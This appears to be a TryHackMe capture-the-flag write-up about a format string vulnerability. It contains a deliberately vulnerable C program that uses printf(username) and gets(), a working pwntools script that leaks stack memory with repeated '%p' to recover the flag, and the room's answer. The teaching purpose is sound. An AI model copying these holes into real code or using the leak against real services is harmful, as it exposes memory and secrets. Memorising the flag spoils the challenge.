
TryHackMe's CTF where you need to exploit a simple format string vulnerability.

For this room I was provided source code of a program written in C.

```
#include <stdio.h>
#include <string.h>

void print_banner(){
        printf( "  ______ _          __      __         _ _   \n"
                " |  ____| |         \\ \\    / /        | | |  \n"
                " | |__  | | __ _  __ \\ \\  / /_ _ _   _| | |_ \n"
                " |  __| | |/ _` |/ _` \\ \\/ / _` | | | | | __|\n"
                " | |    | | (_| | (_| |\\  / (_| | |_| | | |_ \n"
                " |_|    |_|\\__,_|\\__, | \\/ \\__,_|\\__,_|_|\\__|\n"
                "                  __/ |                      \n"
                "                 |___/                       \n"
                "                                             \n"
                "Version 2.1 - Fixed print_flag to not print the flag. Nothing you can do about it!\n"
                "==================================================================\n\n"
              );
}

void print_flag(char *username){
        FILE *f = fopen("flag.txt","r");
        char flag[200];

        fgets(flag, 199, f);
        //printf("%s", flag);

        //The user needs to be mocked for thinking they could retrieve the flag
        printf("Hello, ");
        printf(username);
        printf(". Was version 2.0 too simple for you? Well I don't see no flags being shown now xD xD xD...\n\n");
        printf("Yours truly,\nByteReaper\n\n");
}

void login(){
        char username[100] = "";

        printf("Username: ");
        gets(username);

        // The flag isn't printed anymore. No need for authentication
        print_flag(username);
}

void main(){
        setvbuf(stdin, NULL, _IONBF, 0);
        setvbuf(stdout, NULL, _IONBF, 0);
        setvbuf(stderr, NULL, _IONBF, 0);

        // Start login process
        print_banner();
        login();

        return;
}
```

From this code I can tell:
- `printf(username)` - input is used as a _format string_, not as data. So `%p` makes *printf* print stack values instead of the literal text `%p`.
- The flag is still loaded into a local `char flag[200]` on the stack (only the `printf("%s", flag)` line was commented out — `fgets` wasn't). Each `%p` leaks 8 bytes of stack. Send enough `%p`s and you'll walk right through the `flag[]` buffer.

Exploit code:
```
from pwn import *
import re

p = remote("HOST", PORT)
p.recvuntil(b"Username: ")
p.sendline(b"%p." * 80)          # 80 leaks is plenty
data = p.recvuntil(b". Was version", timeout=5)

leak = b""
for tok in re.findall(rb"0x[0-9a-fA-F]+|\(nil\)", data):
    v = 0 if tok == b"(nil)" else int(tok, 16)
    leak += v.to_bytes(8, "little")

m = re.search(rb"[A-Za-z0-9_]+\{[^}]+\}", leak)
print(m.group().decode() if m else leak)
```

To run this code on kali linux, first I needed to set up python virtual environment:
- `python3 -m venv venv`
- `source venv/bin/activate`
Then install pwntools:
- `pip install pwntools`
Run exploit code:
- `python3 exploit.py`
To exit python virtual environment:
- `deactivate`

After running exploit code, the flag is leaked.

**What is the flag?**
**Answer: THM{format_issues}**
